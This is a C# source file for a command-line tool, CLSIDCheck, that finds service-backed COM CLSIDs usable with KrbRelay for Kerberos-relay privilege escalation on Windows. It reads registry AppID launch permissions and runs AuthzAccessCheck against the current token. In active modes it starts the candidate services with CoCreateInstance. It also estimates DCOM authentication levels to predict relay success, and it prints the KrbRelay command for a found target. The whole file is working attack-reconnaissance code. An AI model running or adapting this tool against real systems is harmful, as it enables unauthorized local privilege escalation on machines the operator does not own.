// CLSIDCheck.cs : csc /nologo CLSIDCheck.cs
// Finds service-backed CLSIDs usable with KrbRelay / CoGetInstanceFromIStorage abuse.
//
// Default (no args): PASSIVE. Reads the registry and runs a real AuthzAccessCheck of each AppID
//   LaunchPermission (ACTIVATE_LOCAL) against the current process token. Starts NOTHING. It predicts
//   launch permission only, not the authentication level (confirmed only at the relay).
// -s / --scan   : ACTIVE. Live-probe every candidate with CoCreateInstance (starts the services).
// -f / --first  : ACTIVE, stop at the first ACTIVABLE.
// -c <clsid...> : ACTIVE probe of the given CLSIDs only.
// -r / --replay : PASSIVE. Reads the DCOM AuthenticationLevel from the registry as a best-effort proxy
//   for ReplayDetect: level >= PKT_INTEGRITY (5) means integrity is likely requested, so the relayed
//   modify likely fails. The real level is often set in the service code via CoInitializeSecurity and is
//   visible ONLY at the relay, so this is a hint, never a verdict. Starts NOTHING.
using System;
using System.Collections.Generic;
using System.Runtime.InteropServices;
using System.Security.AccessControl;
using System.Security.Principal;
using Microsoft.Win32;

class CLSIDCheck {
    [DllImport("ole32.dll")] static extern int CoInitializeEx(IntPtr p, uint coInit);
    [DllImport("ole32.dll")] static extern int CoInitializeSecurity(
        IntPtr sd, int cAuth, IntPtr asAuth, IntPtr r1, uint authn, uint imp, IntPtr authList, uint cap, IntPtr r3);
    [DllImport("ole32.dll")] static extern int CoCreateInstance(
        ref Guid clsid, IntPtr outer, uint ctx, ref Guid iid, out IntPtr ppv);

    [DllImport("kernel32.dll")] static extern IntPtr GetCurrentProcess();
    [DllImport("advapi32.dll", SetLastError = true)]
    static extern bool OpenProcessToken(IntPtr proc, uint access, out IntPtr token);

    [StructLayout(LayoutKind.Sequential)] struct LUID { public uint Low; public int High; }
    [StructLayout(LayoutKind.Sequential)] struct AUTHZ_ACCESS_REQUEST {
        public uint DesiredAccess; public IntPtr PrincipalSelfSid;
        public IntPtr ObjectTypeList; public int ObjectTypeListLength; public IntPtr OptionalArguments;
    }
    [StructLayout(LayoutKind.Sequential)] struct AUTHZ_ACCESS_REPLY {
        public int ResultListLength; public IntPtr GrantedAccessMask;
        public IntPtr SaclEvaluationResults; public IntPtr Error;
    }
    [DllImport("authz.dll", SetLastError = true)]
    static extern bool AuthzInitializeResourceManager(uint flags, IntPtr accessCheck, IntPtr computeGroups,
        IntPtr freeGroups, string name, out IntPtr rm);
    [DllImport("authz.dll", SetLastError = true)]
    static extern bool AuthzInitializeContextFromToken(uint flags, IntPtr token, IntPtr rm,
        IntPtr expiration, LUID id, IntPtr dynGroupArgs, out IntPtr ctx);
    [DllImport("authz.dll", SetLastError = true)]
    static extern bool AuthzAccessCheck(uint flags, IntPtr ctx, ref AUTHZ_ACCESS_REQUEST req, IntPtr auditEvent,
        IntPtr sd, IntPtr optSdArray, int optSdCount, ref AUTHZ_ACCESS_REPLY reply, IntPtr result);
    [DllImport("authz.dll")] static extern bool AuthzFreeContext(IntPtr ctx);
    [DllImport("authz.dll")] static extern bool AuthzFreeResourceManager(IntPtr rm);

    const uint CLSCTX_LOCAL_SERVER = 0x4;
    const uint COM_RIGHTS_ACTIVATE_LOCAL = 0x8;

    struct Cand { public string Clsid; public string AppId; public string Service; }

    // ---------- registry enumeration ----------
    static IEnumerable<Cand> Candidates() {
        using (var root = Registry.LocalMachine.OpenSubKey(@"SOFTWARE\Classes\CLSID"))
        foreach (var c in root.GetSubKeyNames()) {
            Cand? found = null;
            try {
                using (var ck = root.OpenSubKey(c)) {
                    var appid = ck.GetValue("AppID") as string; if (appid == null) continue;
                    using (var ak = Registry.LocalMachine.OpenSubKey(@"SOFTWARE\Classes\AppID\" + appid)) {
                        var svc = ak == null ? null : ak.GetValue("LocalService") as string; if (svc == null) continue;
                        using (var sk = Registry.LocalMachine.OpenSubKey(@"SYSTEM\CurrentControlSet\Services\" + svc)) {
                            if (sk == null) continue;
                            if ((int)(sk.GetValue("Start") ?? 4) == 4) continue;
                            var acct = (sk.GetValue("ObjectName") as string) ?? "";
                            if (acct.IndexOf("LocalSystem", StringComparison.OrdinalIgnoreCase) < 0 &&
                                acct.IndexOf("NetworkService", StringComparison.OrdinalIgnoreCase) < 0) continue;
                            found = new Cand { Clsid = c.Trim('{','}'), AppId = appid, Service = svc };
                        }
                    }
                }
            } catch { }
            if (found.HasValue) yield return found.Value;
        }
    }

    static byte[] ReadLaunch(string appid) {
        using (var ak = Registry.LocalMachine.OpenSubKey(@"SOFTWARE\Classes\AppID\" + appid)) {
            var v = ak == null ? null : ak.GetValue("LaunchPermission") as byte[];
            if (v != null) return v;
        }
        using (var ole = Registry.LocalMachine.OpenSubKey(@"SOFTWARE\Microsoft\Ole"))
            return ole == null ? null : ole.GetValue("DefaultLaunchPermission") as byte[];
    }

    enum V3 { Allowed, Denied, Unknown }

    // ---------- passive: real AuthzAccessCheck ----------
    // A COM LaunchPermission SD often has no owner/group; AuthzAccessCheck needs them, so fill them in.
    static byte[] CompleteSd(byte[] sd) {
        var r = new RawSecurityDescriptor(sd, 0);
        var admins = new SecurityIdentifier(WellKnownSidType.BuiltinAdministratorsSid, null);
        if (r.Owner == null) r.Owner = admins;
        if (r.Group == null) r.Group = admins;
        var buf = new byte[r.BinaryLength];
        r.GetBinaryForm(buf, 0);
        return buf;
    }

    static V3 EvalAuthz(IntPtr ctx, byte[] rawSd) {
        if (rawSd == null) return V3.Unknown;
        byte[] sd; try { sd = CompleteSd(rawSd); } catch { return V3.Unknown; }
        GCHandle pin = GCHandle.Alloc(sd, GCHandleType.Pinned);
        IntPtr granted = Marshal.AllocHGlobal(4), err = Marshal.AllocHGlobal(4);
        try {
            var req = new AUTHZ_ACCESS_REQUEST { DesiredAccess = COM_RIGHTS_ACTIVATE_LOCAL };
            var reply = new AUTHZ_ACCESS_REPLY {
                ResultListLength = 1, GrantedAccessMask = granted, Error = err, SaclEvaluationResults = IntPtr.Zero };
            bool ok = AuthzAccessCheck(0, ctx, ref req, IntPtr.Zero, pin.AddrOfPinnedObject(),
                IntPtr.Zero, 0, ref reply, IntPtr.Zero);
            if (!ok) return V3.Unknown;
            int g = Marshal.ReadInt32(granted);
            return (g & (int)COM_RIGHTS_ACTIVATE_LOCAL) != 0 ? V3.Allowed : V3.Denied;
        } catch { return V3.Unknown; }
        finally { pin.Free(); Marshal.FreeHGlobal(granted); Marshal.FreeHGlobal(err); }
    }

    // Fallback heuristic if AuthZ is unavailable: first ACE matching a token SID with a local-activate
    // bit decides (deny wins by order).
    static HashSet<string> TokenSids() {
        var set = new HashSet<string>();
        var id = WindowsIdentity.GetCurrent();
        set.Add(id.User.Value);
        foreach (var g in id.Groups) set.Add(g.Value);
        return set;
    }
    static V3 EvalHeuristic(byte[] sd, HashSet<string> sids) {
        if (sd == null) return V3.Unknown;
        RawSecurityDescriptor rsd; try { rsd = new RawSecurityDescriptor(sd, 0); } catch { return V3.Unknown; }
        var dacl = rsd.DiscretionaryAcl;
        if (dacl == null) return V3.Allowed;
        const int need = 0x1 | 0x2 | 0x8;
        foreach (GenericAce ace in dacl) {
            var ca = ace as CommonAce; if (ca == null) continue;
            if (!sids.Contains(ca.SecurityIdentifier.Value)) continue;
            if ((ca.AccessMask & need) == 0) continue;
            if (ca.AceQualifier == AceQualifier.AccessDenied) return V3.Denied;
            if (ca.AceQualifier == AceQualifier.AccessAllowed) return V3.Allowed;
        }
        return V3.Denied;
    }

    static void Passive() {
        IntPtr hToken, hRM = IntPtr.Zero, hCtx = IntPtr.Zero;
        bool authz = false;
        try {
            if (OpenProcessToken(GetCurrentProcess(), 0x8 /*TOKEN_QUERY*/, out hToken) &&
                AuthzInitializeResourceManager(1 /*NO_AUDIT*/, IntPtr.Zero, IntPtr.Zero, IntPtr.Zero, null, out hRM)) {
                LUID zero = new LUID();
                if (AuthzInitializeContextFromToken(0, hToken, hRM, IntPtr.Zero, zero, IntPtr.Zero, out hCtx))
                    authz = true;
            }
        } catch { authz = false; }

        var sids = TokenSids();
        Console.WriteLine("CLSID                                  Service              Launch ({0}, nothing started)",
            authz ? "AuthzAccessCheck" : "heuristic fallback");
        foreach (var c in Candidates()) {
            byte[] sd = ReadLaunch(c.AppId);
            V3 v = authz ? EvalAuthz(hCtx, sd) : V3.Unknown;
            if (v == V3.Unknown && sd != null) v = EvalHeuristic(sd, sids);
            char mark; string label;
            switch (v) {
                case V3.Allowed: mark = '+'; label = "LAUNCH ALLOWED: token can start the service (candidate)"; break;
                case V3.Unknown: mark = '~'; label = "UNKNOWN: no launch ACL, Windows default applies (test it)"; break;
                default:         mark = '-'; label = "LAUNCH DENIED: token not granted local activation"; break;
            }
            Console.WriteLine("[{0}] {1}  {2,-18}  {3}", mark, c.Clsid, c.Service, label);
        }
        if (hCtx != IntPtr.Zero) AuthzFreeContext(hCtx);
        if (hRM != IntPtr.Zero) AuthzFreeResourceManager(hRM);
        Console.WriteLine();
        Console.WriteLine("Passive: launch permission only, not the auth level. Confirm with -c <clsid> or the relay.");
        Console.WriteLine("Legend: [+] launch allowed  [~] default/unknown ACL (test it)  [-] launch denied");
    }

    // ---------- passive: authentication-level registry hint (ReplayDetect proxy) ----------
    // RPC_C_AUTHN_LEVEL names, indexed by value (1..6).
    static readonly string[] LvlName = { "", "NONE", "CONNECT", "CALL", "PKT", "PKT_INTEGRITY", "PKT_PRIVACY" };

    static int? RegDword(string path, string name) {
        using (var k = Registry.LocalMachine.OpenSubKey(path)) {
            var v = k == null ? null : k.GetValue(name);
            return v is int ? (int?)(int)v : null;
        }
    }

    // level >= PKT_INTEGRITY (5) => integrity likely => ReplayDetect probable => the relayed write likely
    // fails. A service that sets its level in CoInitializeSecurity overrides this, so it is only a hint.
    static void ReplayHint() {
        int? def = RegDword(@"SOFTWARE\Microsoft\Ole", "LegacyAuthenticationLevel");
        Console.WriteLine("CLSID                                  Service              Auth level (registry hint, NOT the real ReplayDetect)");
        foreach (var c in Candidates()) {
            int? appLvl = RegDword(@"SOFTWARE\Classes\AppID\" + c.AppId, "AuthenticationLevel");
            int? eff = appLvl ?? def;
            string src = appLvl.HasValue ? "AppID" : "Ole default";
            char mark; string label;
            if (!eff.HasValue) {
                mark = '~'; label = "no AuthenticationLevel in registry: set in code, test at the relay";
            } else {
                string n = eff.Value >= 1 && eff.Value <= 6 ? LvlName[eff.Value] : eff.Value.ToString();
                if (eff.Value >= 5) { mark = '-'; label = n + " (" + eff.Value + ") from " + src + ": integrity likely (ReplayDetect) -> likely loser"; }
                else { mark = '+'; label = n + " (" + eff.Value + ") from " + src + ": no integrity -> candidate"; }
            }
            Console.WriteLine("[{0}] {1}  {2,-18}  {3}", mark, c.Clsid, c.Service, label);
        }
        Console.WriteLine();
        Console.WriteLine("Hint only: the real ReplayDetect is negotiated at activation (often via CoInitializeSecurity");
        Console.WriteLine("in the service code) and is visible ONLY at the relay. Confirm with KrbRelay / Find-Winner.ps1.");
        Console.WriteLine("Legend: [+] no integrity (candidate)  [-] integrity likely (loser)  [~] not in registry (test it)");
    }

    // ---------- active: live activation probe ----------
    static int TryActivate(Guid clsid) {
        Guid iid = new Guid("00000000-0000-0000-C000-000000000046"); // IID_IUnknown
        IntPtr ppv;
        int hr = CoCreateInstance(ref clsid, IntPtr.Zero, CLSCTX_LOCAL_SERVER, ref iid, out ppv);
        if (ppv != IntPtr.Zero) Marshal.Release(ppv);
        return hr;
    }

    // DISABLED is the only reliable failure. ACCESS DENIED is NOT: KrbRelay only needs the service to
    // start + its auth callback, which often fires before the object access check (e.g. 000c101c).
    static void Classify(int hr, out char mark, out string label) {
        switch ((uint)hr) {
            case 0x80070422: mark = '-'; label = "DISABLED: service disabled, KrbRelay will fail"; return;
            case 0x80040154: mark = '-'; label = "NOT REGISTERED: class absent"; return;
            case 0x80070005: mark = '~'; label = "CANDIDATE: service reachable, object access denied (often relayable)"; return;
            case 0x8007041D: mark = '~'; label = "CANDIDATE: service slow to start (retry)"; return;
            default:
                if (hr >= 0) { mark = '+'; label = "ACTIVABLE: service started, strong candidate"; }
                else { mark = '~'; label = "CANDIDATE: post-start error, test at the relay"; }
                return;
        }
    }

    static void InitCom() {
        // Without CoInitializeSecurity every activation returns REGDB_E_CLASSNOTREG.
        CoInitializeEx(IntPtr.Zero, 0);  // COINIT_MULTITHREADED
        // CONNECT / IMPERSONATE / EOAC_DYNAMIC_CLOAKING, like KrbRelay; cAuth=-1 => default auth services
        CoInitializeSecurity(IntPtr.Zero, -1, IntPtr.Zero, IntPtr.Zero, 2, 3, IntPtr.Zero, 0x40, IntPtr.Zero);
    }

    static void Active(IEnumerable<string> clsids, bool stopAtFirst) {
        InitCom();
        Console.WriteLine("CLSID                                  Verdict (active, services are started)");
        foreach (var s in clsids) {
            Guid g; if (!Guid.TryParse(s, out g)) continue;
            int hr = TryActivate(g);
            char mark; string label; Classify(hr, out mark, out label);
            Console.WriteLine("[{0}] {1}  {2} (0x{3:X8})", mark, g, label, (uint)hr);
            if (stopAtFirst && mark == '+') {
                Console.WriteLine();
                Console.WriteLine("First ACTIVABLE found, stopping. Relay it: KrbRelay.exe -spn <spn> -clsid " + g + " -port <port>");
                return;
            }
        }
        Console.WriteLine();
        Console.WriteLine("Legend: [+] strong candidate  [~] candidate to test  [-] out. Confirm the auth level at the relay.");
    }

    static IEnumerable<string> CandidateClsids() {
        foreach (var c in Candidates()) yield return c.Clsid;
    }

    // Raw candidate CLSIDs, one per line, for scripting (e.g. the Find-Winner loop). Starts nothing.
    static void List() {
        foreach (var c in Candidates()) Console.WriteLine(c.Clsid);
    }

    static void Usage() {
        Console.WriteLine("CLSIDCheck - find service-backed CLSIDs for KrbRelay");
        Console.WriteLine("  CLSIDCheck.exe                 passive: AuthzAccessCheck of launch permission, starts nothing (default)");
        Console.WriteLine("  CLSIDCheck.exe -s|--scan       active: probe every candidate (starts the services)");
        Console.WriteLine("  CLSIDCheck.exe -f|--first      active: stop at the first ACTIVABLE");
        Console.WriteLine("  CLSIDCheck.exe -c <clsid>...   active: probe only the given CLSIDs");
        Console.WriteLine("  CLSIDCheck.exe -r|--replay     passive: registry hint of the DCOM auth level (ReplayDetect proxy), starts nothing");
        Console.WriteLine("  CLSIDCheck.exe -L|--list       print candidate CLSIDs, one per line (for scripting)");
        Console.WriteLine("  CLSIDCheck.exe -h|--help       this help");
    }

    static void Main(string[] args) {
        if (args.Length == 0) { Passive(); return; }
        switch (args[0]) {
            case "-h": case "--help": Usage(); return;
            case "-r": case "--replay": ReplayHint(); return;
            case "-L": case "--list": List(); return;
            case "-s": case "--scan": Active(CandidateClsids(), false); return;
            case "-f": case "--first": Active(CandidateClsids(), true); return;
            case "-c": case "--clsid":
                if (args.Length < 2) { Usage(); return; }
                var rest = new List<string>(args); rest.RemoveAt(0);
                Active(rest, false); return;
            default:
                Active(new List<string>(args), false); return;
        }
    }
}
